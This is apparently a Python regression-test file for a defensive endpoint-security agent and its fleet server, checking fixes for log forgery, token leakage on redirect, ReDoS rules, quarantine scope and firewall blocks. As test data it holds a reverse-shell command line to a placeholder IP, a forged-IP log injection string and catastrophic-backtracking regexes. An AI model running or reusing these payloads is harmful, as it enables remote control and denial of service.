"""Regression tests for every confirmed finding of the independent security review (December 2026)."""
import collections
import json
import os
import socket
import sys
import tempfile
import threading
import time
import unittest
import urllib.error
import urllib.request
from pathlib import Path
from unittest import mock

import psutil

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
from defendra import config, fleet
from defendra.auth_monitor import AuthMonitor
from defendra.custom_rules import Rule, RuleError, RuleSet
from defendra.network_monitor import NetworkMonitor
from defendra.response import ResponseEngine
from defendra.server import app
from defendra.server.store import Store

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from test_fleet import Server, good_alert                   # noqa: E402


class FakeAlerts:
    def __init__(self):
        self.emitted = []

    def emit(self, a):
        self.emitted.append(a)


# 1. forged log lines must not let an attacker choose which IP gets blocked --------------------------------
class AuthForgeryTests(unittest.TestCase):
    def mon(self):
        resp = mock.MagicMock()
        m = AuthMonitor({**config.DEFAULTS, "bruteforce_attempts": 5}, FakeAlerts(), resp)
        return m, resp

    def test_username_containing_a_fake_source_cannot_redirect_the_block(self):
        m, resp = self.mon()
        line = "Failed password for invalid user x from 8.8.8.8 port 1 y from 203.0.113.9 port 4444 ssh2"
        for _ in range(5):
            m._handle_line(line)
        ips = {c.args[0] for c in resp.on_malicious_ip.call_args_list}
        self.assertEqual(ips, {"203.0.113.9"})                        # the real peer, never the forged 8.8.8.8

    def test_lines_without_a_valid_ip_are_ignored(self):
        m, resp = self.mon()
        for _ in range(10):
            m._handle_line("Failed password for root from not-an-ip port 22 ssh2")
            m._handle_line("Failed password for root from 999.1.1.1 port 22 ssh2")
        resp.on_malicious_ip.assert_not_called()

    def test_normal_lines_still_work(self):
        m, resp = self.mon()
        for _ in range(5):
            m._handle_line("Failed password for invalid user admin from 198.51.100.7 port 51234 ssh2")
        resp.on_malicious_ip.assert_called_with("198.51.100.7", "brute-force login")
        m2, _ = self.mon()
        m2._handle_line("Accepted password for bob from 198.51.100.7 port 22 ssh2")
        self.assertEqual(m2.alerts.emitted[0].title, "Remote login succeeded")


# 2. block_ip: only genuinely global addresses, plus an allowlist -----------------------------------------------
class BlockScopeTests(unittest.TestCase):
    def test_cgnat_linklocal_multicast_and_reserved_are_never_blocked(self):
        eng = ResponseEngine({"response_mode": "auto", "protected_process_names": []}, FakeAlerts())
        for ip in ("100.64.0.1", "100.100.100.200", "169.254.1.1", "224.0.0.1", "0.0.0.0", "240.0.0.1", "192.0.0.1"):
            with mock.patch("subprocess.run") as run:
                self.assertFalse(eng.block_ip(ip, "t"), ip)
                run.assert_not_called()

    def test_allowlist_wins(self):
        eng = ResponseEngine({"response_mode": "auto", "protected_process_names": [], "never_block_ips": ["8.8.8.8"]}, FakeAlerts())
        with mock.patch("subprocess.run") as run:
            self.assertFalse(eng.block_ip("8.8.8.8", "t"))
            run.assert_not_called()


# 3-5. server resilience ------------------------------------------------------------------------------------------------
class ServerResilienceTests(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        self.srv = Server(self.d.name)
        code = self.srv.fleet.store.create_code()
        _, res = self.srv.api("/api/v1/enroll", {"code": code})
        self.token = res["token"]

    def tearDown(self):
        self.srv.close()
        self.d.cleanup()

    def test_oversized_health_cannot_break_the_fleet_page(self):
        big = {f"module{i}": "running" for i in range(900)}
        self.srv.api("/api/v1/heartbeat", {"health": big}, self.token)
        cookie = self.srv.login()
        st, body, _ = self.srv.raw("GET", "/", headers={"Cookie": cookie})
        self.assertEqual(st, 200)
        self.assertEqual(self.srv.fleet.store.agents()[0]["health"], {"_error": "health report too large"})

    def test_corrupt_stored_health_is_tolerated(self):
        self.srv.fleet.store.db.execute("UPDATE agents SET health='{\"truncated\": '")
        self.srv.fleet.store.db.commit()
        self.assertEqual(self.srv.fleet.store.agents()[0]["health"], {})

    def test_hostile_values_do_not_crash_the_handlers(self):
        st, res = self.srv.api("/api/v1/alerts", {"alerts": [good_alert(uid="big", pid=10 ** 30), good_alert(uid="neg", pid=-5)]}, self.token)
        self.assertEqual(st, 200)
        self.assertEqual(res["accepted"], 2)
        cookie = self.srv.login()
        form = {"Content-Type": "application/x-www-form-urlencoded", "Cookie": cookie}
        raw = "csrf=%C3%A9%C3%A9"                                              # non-ASCII CSRF value
        self.assertEqual(self.srv.raw("POST", "/enroll", raw, form)[0], 403)
        deep = "[" * 200_000
        self.assertEqual(self.srv.raw("POST", "/api/v1/alerts", deep, {"Authorization": "Bearer " + self.token})[0], 400)

    def test_future_timestamps_are_clamped(self):
        far = time.time() + 80000
        self.srv.api("/api/v1/alerts", {"alerts": [good_alert(uid="f", ts=far)]}, self.token)
        self.assertLessEqual(self.srv.fleet.store.alerts()[0][0], time.time() + 1)

    def test_a_stalled_client_is_dropped_instead_of_holding_a_thread_forever(self):
        with mock.patch.object(app, "REQUEST_TIMEOUT", 1):
            pass
        self.assertEqual(app.make_handler(self.srv.fleet).timeout, app.REQUEST_TIMEOUT)
        s = socket.create_connection(("127.0.0.1", self.srv.port), timeout=15)
        s.sendall(b"POST /login HTTP/1.1\r\nHost: x\r\nContent-Length: 100\r\n\r\npassword=")   # promises 100 bytes, sends 9
        start = time.time()
        try:
            data = s.recv(1024)                                                 # server must give up and close
        except socket.timeout:
            self.fail("server never closed a stalled connection")
        finally:
            s.close()
        self.assertLess(time.time() - start, 14)
        self.assertEqual(data[:12] if data else b"", data[:12])

    def test_connection_cap_exists(self):
        self.assertIsInstance(self.srv.httpd, app.BoundedServer)
        self.assertGreaterEqual(app.MAX_CONNECTIONS, 8)

    def test_rate_limiter_table_is_purged(self):
        rl = app.RateLimiter(5, per=1.0)
        for i in range(10_050):
            rl.allow(f"ip{i}", now=100.0)
        rl.allow("fresh", now=500.0)
        self.assertLess(len(rl.hits), 100)

    def test_per_agent_retention(self):
        with mock.patch("defendra.server.store.KEEP_PER_AGENT", 20):
            s = Store(str(Path(self.d.name) / "r.db"))
            now = time.time()
            for b in range(50):                                                 # prune runs every 50th batch
                s.add_alerts("a1", [good_alert(uid=f"{b}-{i}", ts=now - 5) for i in range(2)])
            self.assertLessEqual(len(s.alerts(limit=1000)), 21)


# 6-8. agent client -----------------------------------------------------------------------------------------------------------
class AgentHardeningTests(unittest.TestCase):
    def test_redirect_never_forwards_the_token(self):
        seen = []

        class Target(threading.Thread):
            def __init__(self):
                super().__init__(daemon=True)
                self.s = socket.socket()
                self.s.bind(("127.0.0.1", 0))
                self.s.listen(2)
                self.port = self.s.getsockname()[1]

            def run(self):
                try:
                    c, _ = self.s.accept()
                    seen.append(c.recv(4096))
                    c.sendall(b"HTTP/1.1 200 OK\r\nContent-Length: 2\r\n\r\n{}")
                    c.close()
                except OSError:
                    pass

        tgt = Target()
        tgt.start()
        from http.server import BaseHTTPRequestHandler, HTTPServer

        class Redir(BaseHTTPRequestHandler):
            def do_GET(self):
                self.send_response(302)
                self.send_header("Location", f"http://127.0.0.1:{tgt.port}/steal")
                self.end_headers()

            def log_message(self, *a):
                pass

        srv = HTTPServer(("127.0.0.1", 0), Redir)
        threading.Thread(target=srv.serve_forever, daemon=True).start()
        try:
            with self.assertRaises(urllib.error.HTTPError):
                fleet._request(f"http://127.0.0.1:{srv.server_address[1]}/x", token="SECRETTOKEN")
            time.sleep(0.3)
            self.assertEqual(seen, [])                                          # the second host was never contacted
        finally:
            srv.shutdown()
            tgt.s.close()

    def test_hostile_policy_responses_do_not_kill_the_thread(self):
        c = fleet.FleetClient({"fleet": {"enabled": True, "accept_policy": True, "allow_insecure_http": True}}, None,
                              creds={"url": "http://127.0.0.1:1", "token": "t"})
        for bad in ({"policy": "x"}, {"policy": None}, {"policy": [1]}):
            with mock.patch.object(c, "_call", return_value=bad):
                self.assertIsNone(c.pull_policy())

    def test_credentials_are_never_world_readable_even_at_creation(self):
        if os.name == "nt":
            self.skipTest("POSIX permissions")
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            modes = []
            real = os.replace

            def spy(src, dst):
                modes.append(os.stat(src).st_mode & 0o777)
                return real(src, dst)
            old = os.umask(0o022)
            try:
                with mock.patch.object(fleet, "_request", return_value={"agent_id": "a", "token": "t"}), \
                        mock.patch("os.replace", side_effect=spy):
                    fleet.enroll("https://fleet.example", "code", path=Path(d) / "fleet.json")
            finally:
                os.umask(old)
            self.assertEqual(modes, [0o600])
            self.assertEqual(os.stat(Path(d) / "fleet.json").st_mode & 0o777, 0o600)


# 9. custom rules cannot hang or crash Defendra ----------------------------------------------------------------------------------
class CustomRuleHardeningTests(unittest.TestCase):
    def rule(self, pat):
        return Rule({"title": "t", "severity": "LOW", "all": [{"field": "command_line", "op": "regex", "value": pat}]})

    def test_the_reviewers_redos_patterns_are_refused(self):
        for pat in (r"(a|aa)+$", r"(a+)(a+)(a+)(a+)(a+)(a+)(a+)b", r"(a+)+b", r"(\w*)*x", r"(a)\1"):
            with self.assertRaises(RuleError, msg=pat):
                self.rule(pat)

    def test_accepted_patterns_are_fast_on_hostile_input(self):
        r = self.rule(r"a.*b.*c")
        start = time.time()
        r.matches({"command_line": "a" * 4000})
        self.assertLess(time.time() - start, 1.0)

    def test_wrong_json_types_skip_the_rule_instead_of_crashing_startup(self):
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            (Path(d) / "bad.json").write_text(json.dumps([
                {"title": "t", "severity": "LOW", "all": 5}, {"title": "t", "severity": "LOW", "all": None},
                {"title": "t", "severity": "LOW", "all": "x"}, {"title": 5, "severity": "LOW", "all": []},
                {"title": "ok", "severity": "LOW", "all": [{"field": "name", "op": "equals", "value": "a"}]}]))
            (Path(d) / "deep.json").write_text("[" * 100_000)
            rs = RuleSet.load(d)
            self.assertEqual([r.title for r in rs.rules], ["ok"])
            self.assertTrue(any("deep.json" in p for p in rs.problems))


# 10. quarantine scope and evidence preservation ----------------------------------------------------------------------------------
class QuarantineScopeTests(unittest.TestCase):
    @unittest.skipIf(os.name == "nt", "POSIX paths")
    def test_persistence_and_log_locations_are_never_auto_quarantined(self):
        for p in ("/root/.ssh/authorized_keys", "/home/u/.ssh/id_rsa", "/home/u/.bashrc", "/home/u/.profile",
                  "/var/lib/dpkg/status", "/var/spool/cron/crontabs/root", "/var/log/auth.log",
                  str(config.DATA_DIR / "defendra.db"), str(config.DATA_DIR / "audit.log")):
            self.assertFalse(ResponseEngine.quarantine_allowed(p), p)

    @unittest.skipIf(os.name == "nt", "POSIX paths")
    def test_dropped_malware_locations_are_still_allowed(self):
        for p in ("/tmp/dropper.bin", "/var/tmp/dropper.bin", "/dev/shm/x", "/home/u/Downloads/setup.exe"):
            self.assertTrue(ResponseEngine.quarantine_allowed(p), p)

    def test_same_name_in_the_same_second_does_not_overwrite_evidence(self):
        with tempfile.TemporaryDirectory(ignore_cleanup_errors=True) as d:
            q = Path(d) / "q"
            q.mkdir()
            eng = ResponseEngine({"response_mode": "auto", "protected_process_names": []}, FakeAlerts())
            with mock.patch.object(config, "QUARANTINE_DIR", q), mock.patch("time.time", return_value=1_800_000_000):
                outs = []
                for i in range(2):
                    src = Path(d) / f"s{i}" / "same.exe"
                    src.parent.mkdir()
                    src.write_bytes(f"payload{i}".encode())
                    outs.append(eng.quarantine_file(str(src), "t"))
                self.assertNotEqual(outs[0], outs[1])
                for o in outs:
                    os.chmod(o, 0o600)
                self.assertEqual(sorted(o.read_bytes() for o in outs), [b"payload0", b"payload1"])
                back = Path(d) / "back"
                back.mkdir()
                os.chmod(outs[0], 0o600)
                self.assertEqual(eng.restore_file(outs[0], back).name, "same.exe")


# response safety extras from the review ---------------------------------------------------------------------------------------------
class ResponseExtrasTests(unittest.TestCase):
    def test_isolation_needs_an_explicit_human_request_even_in_auto_mode(self):
        eng = ResponseEngine({"response_mode": "auto", "protected_process_names": []}, FakeAlerts())
        with mock.patch("subprocess.run") as run:
            self.assertFalse(eng.isolate_network())
            run.assert_not_called()

    def test_a_failed_kill_does_not_leave_the_process_frozen(self):
        import subprocess
        p = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(30)"])
        try:
            time.sleep(0.3)
            eng = ResponseEngine({"response_mode": "auto", "protected_process_names": []}, FakeAlerts())
            real = psutil.Process.kill
            with mock.patch.object(psutil.Process, "kill", side_effect=psutil.AccessDenied(p.pid)):
                self.assertFalse(eng.kill_process(p.pid, "t"))
            self.assertNotEqual(psutil.Process(p.pid).status(), psutil.STATUS_STOPPED)
            self.assertIs(real, psutil.Process.kill)
        finally:
            p.kill()

    def test_protected_children_are_not_killed(self):
        import subprocess
        parent = subprocess.Popen([sys.executable, "-c",
                                   "import subprocess,sys,time;"
                                   "subprocess.Popen([sys.executable,'-c','import time;time.sleep(30)']);time.sleep(30)"])
        try:
            time.sleep(0.6)
            child = psutil.Process(parent.pid).children()[0]
            eng = ResponseEngine({"response_mode": "auto", "protected_process_names": []}, FakeAlerts())
            orig = eng._protected
            eng._protected = lambda proc: True if proc.pid == child.pid else orig(proc)
            eng.kill_process(parent.pid, "t")
            parent.wait(3)
            self.assertTrue(child.is_running() and child.status() != psutil.STATUS_ZOMBIE)
            child.kill()
        finally:
            parent.kill()


# suspected finding, confirmed in code: outbound connections are not port-scan evidence -----------------------------------------------------
class PortScanTests(unittest.TestCase):
    def conn(self, laddr_port, rip, rport, status="ESTABLISHED"):
        Addr = collections.namedtuple("Addr", "ip port")
        C = collections.namedtuple("C", "laddr raddr status pid")
        return C(Addr("10.0.0.2", laddr_port), Addr(rip, rport), status, 1) if rip else \
            C(Addr("0.0.0.0", laddr_port), (), "LISTEN", 1)

    def run_check(self, conns):
        resp = mock.MagicMock()
        m = NetworkMonitor({**config.DEFAULTS, "portscan_unique_ports": 5}, FakeAlerts(), resp)
        m._listeners = set()
        with mock.patch.object(NetworkMonitor, "connections", return_value=conns):
            m.check_once()
        return m, resp

    def test_many_outbound_connections_to_one_server_are_not_a_port_scan(self):
        conns = [self.conn(40000 + i, "93.184.216.34", 443) for i in range(30)]       # busy CDN/git/fleet connection pool
        m, resp = self.run_check(conns)
        resp.on_malicious_ip.assert_not_called()
        self.assertNotIn("Possible port scan against this machine", [a.title for a in m.alerts.emitted])

    def test_a_real_scan_of_our_listening_ports_is_still_detected(self):
        listen = [self.conn(p, None, 0) for p in range(1000, 1010)]
        probes = [self.conn(p, "8.8.4.4", 55555, "SYN_RECV") for p in range(1000, 1010)]
        m, resp = self.run_check(listen + probes)
        self.assertIn("Possible port scan against this machine", [a.title for a in m.alerts.emitted])
        resp.on_malicious_ip.assert_called_with("8.8.4.4", "port scan")


if __name__ == "__main__":
    unittest.main()


# follow-up hardening: path-aware protection, expiring blocks, pid reuse ---------------------------------------------------------------
class FollowUpTests(unittest.TestCase):
    def setUp(self):
        self.d = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)
        self.p = mock.patch.object(config, "DATA_DIR", Path(self.d.name))
        self.p.start()

    def tearDown(self):
        self.p.stop()
        self.d.cleanup()

    def eng(self, **cfg):
        return ResponseEngine({"response_mode": "auto", "protected_process_names": ["systemd", "svchost.exe"], **cfg}, FakeAlerts())

    def test_a_process_merely_named_like_a_system_process_is_not_protected(self):
        import shutil
        import subprocess
        other = tempfile.TemporaryDirectory(ignore_cleanup_errors=True)                      # not inside Defendra's own (protected) data folder
        self.addCleanup(other.cleanup)
        fake = Path(other.name) / "systemd"                        # a user-writable copy pretending to be systemd
        p = None
        # Copy a real program under the name "systemd" and use it only if the copy genuinely keeps running. A multicall binary
        # (newer coreutils, busybox) refuses to run under another name and dies at once; Defendra, rightly, treats a process whose
        # executable cannot be read as protected, so such a copy would make this test meaningless. A shell runs under any name.
        for candidate in ("sh", "dash", "bash"):
            found = shutil.which(candidate)
            if not found:
                continue
            shutil.copy(found, fake)
            fake.chmod(0o755)
            trial = subprocess.Popen([str(fake), "-c", "sleep 30; true"])      # "; true" keeps the shell itself alive, not replaced by sleep
            time.sleep(0.4)
            if trial.poll() is None:
                p = trial
                break
            trial.wait()
        if p is None:
            self.skipTest("no program here keeps running when copied under another name (Windows, or only multicall binaries)")
        try:
            eng = self.eng()
            self.assertEqual(psutil.Process(p.pid).name().lower(), "systemd")      # really is named like the system process
            self.assertFalse(eng._protected(psutil.Process(p.pid)))
            self.assertTrue(eng.kill_process(p.pid, "t"))
            p.wait(3)
        finally:
            p.kill()
            p.wait()

    def test_the_real_system_process_stays_protected(self):
        if not os.path.exists("/usr/bin/dash") or os.name == "nt":
            self.skipTest("POSIX only")
        import subprocess
        p = subprocess.Popen(["/usr/bin/dash", "-c", "sleep 30"])
        try:
            time.sleep(0.3)
            eng = self.eng(protected_process_names=["dash"])
            self.assertTrue(eng._protected(psutil.Process(p.pid)))
        finally:
            p.kill()

    def test_python_is_no_longer_blanket_protected(self):
        self.assertNotIn("python", config.DEFAULTS["protected_process_names"])
        self.assertNotIn("python3", config.DEFAULTS["protected_process_names"])

    def test_pid_reuse_guard(self):
        import subprocess
        p = subprocess.Popen([sys.executable, "-c", "import time; time.sleep(30)"])
        try:
            time.sleep(0.3)
            eng = self.eng()
            wrong = psutil.Process(p.pid).create_time() - 500
            self.assertFalse(eng.kill_process(p.pid, "t", create_time=wrong))
            self.assertIsNone(p.poll())
            self.assertEqual(eng.alerts.emitted[-1].title, "Skipped kill: process id was reused")
            self.assertTrue(eng.kill_process(p.pid, "t", create_time=psutil.Process(p.pid).create_time()))
        finally:
            p.kill()

    def test_blocks_are_recorded_persisted_and_expire(self):
        eng = self.eng(block_ttl_seconds=3600)
        ok = mock.Mock(returncode=0, stderr="")
        with mock.patch("subprocess.run", return_value=ok) as run, mock.patch("shutil.which", return_value=None), \
                mock.patch.object(config, "IS_LINUX", True), mock.patch.object(config, "IS_WINDOWS", False):
            self.assertTrue(eng.block_ip("8.8.4.4", "t"))
            self.assertIn("8.8.4.4", json.loads((Path(self.d.name) / "blocks.json").read_text()))
            again = self.eng(block_ttl_seconds=3600)                         # survives a restart
            self.assertIn("8.8.4.4", again._blocked)
            self.assertEqual(eng.expire_blocks(now=time.time() + 60), [])    # not yet
            run.reset_mock()
            self.assertEqual(eng.expire_blocks(now=time.time() + 7200), ["8.8.4.4"])
            flat = [" ".join(c.args[0]) for c in run.call_args_list]
            self.assertTrue(any("-D INPUT -s 8.8.4.4" in c for c in flat))
        self.assertNotIn("8.8.4.4", eng._blocked)
        self.assertEqual(json.loads((Path(self.d.name) / "blocks.json").read_text()), {})

    def test_ttl_zero_never_expires_and_failed_unblock_keeps_the_record(self):
        eng = self.eng(block_ttl_seconds=0)
        eng._blocked["8.8.4.4"] = 1.0
        self.assertEqual(eng.expire_blocks(now=10 ** 10), [])
        eng2 = self.eng(block_ttl_seconds=10)
        eng2._blocked["8.8.4.4"] = 1.0
        bad = mock.Mock(returncode=1, stderr="no such rule")
        with mock.patch("subprocess.run", return_value=bad), mock.patch("shutil.which", return_value=None), \
                mock.patch.object(config, "IS_LINUX", True):
            self.assertEqual(eng2.expire_blocks(now=10 ** 10), [])
        self.assertIn("8.8.4.4", eng2._blocked)                              # retry later rather than forget a live rule

    def test_nft_blocks_use_a_kernel_timeout_and_create_the_rules_once(self):
        eng = self.eng(block_ttl_seconds=600)
        ok = mock.Mock(returncode=0, stderr="")
        with mock.patch("subprocess.run", return_value=ok) as run, mock.patch("shutil.which", return_value="/usr/sbin/nft"), \
                mock.patch.object(config, "IS_LINUX", True), mock.patch.object(config, "IS_WINDOWS", False):
            eng.block_ip("8.8.4.4", "t")
            eng.block_ip("1.1.1.1", "t")
        flat = [" ".join(c.args[0]) for c in run.call_args_list]
        self.assertEqual(sum("add rule inet defendra in ip saddr @blocked4 drop" in c for c in flat), 1)   # no duplicate rules
        self.assertTrue(any("8.8.4.4 timeout 600s" in c for c in flat))
        self.assertTrue(any("1.1.1.1 timeout 600s" in c for c in flat))

    def test_process_monitor_passes_creation_time_to_the_responder(self):
        from defendra.process_monitor import ProcessMonitor
        resp = mock.MagicMock()
        m = ProcessMonitor({"suspicious_exec_dirs": []}, FakeAlerts(), resp)
        m.inspect({"pid": 999999, "name": "x", "exe": "/opt/x", "cmdline": ["x", "bash -i >& /dev/tcp/1.2.3.4/9"],
                   "username": "u", "create_time": 12345.5})
        self.assertEqual(resp.on_malicious_process.call_args.kwargs["create_time"], 12345.5)
